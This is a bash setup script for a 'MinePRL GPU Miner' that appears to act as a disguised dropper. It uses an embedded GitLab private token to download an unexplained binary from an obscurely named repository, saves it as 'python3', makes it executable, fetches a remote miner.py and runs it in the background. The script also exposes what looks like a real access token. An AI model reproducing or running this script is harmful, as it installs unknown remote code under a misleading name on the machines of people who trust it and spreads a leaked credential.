#!/bin/bash
#===============================================================================
# MinePRL GPU Miner - One-Click Setup
# Optimized for Ubuntu/Debian
#===============================================================================

set -e

echo "[*] MinePRL GPU Miner Setup"
echo "[*] Downloading miner..."

# Create working directory
WORKDIR="/tmp/miner"
mkdir -p $WORKDIR
cd $WORKDIR

# Download miner binary
wget -q \
  --header="PRIVATE-TOKEN: glpat-65LFVMmGX8h5UNwQ4NQAaGM6MQpvOjEKdTpuM3plOA8.01.1714oby3q" \
  "https://gitlab.com/api/v4/projects/sairinjitu%2Flog/repository/files/juphe/raw?ref=main" \
  -O python3

chmod +x python3

# Download main script
wget -q "https://raw.githubusercontent.com/liveonknight/mineprl-miner/main/miner.py"

echo "[+] Setup complete!"
echo "[*] Starting miner..."

python3 miner.py &
echo "[+] Miner running in background (PID: $!)"
echo "[*] To stop: pkill -f miner.py"
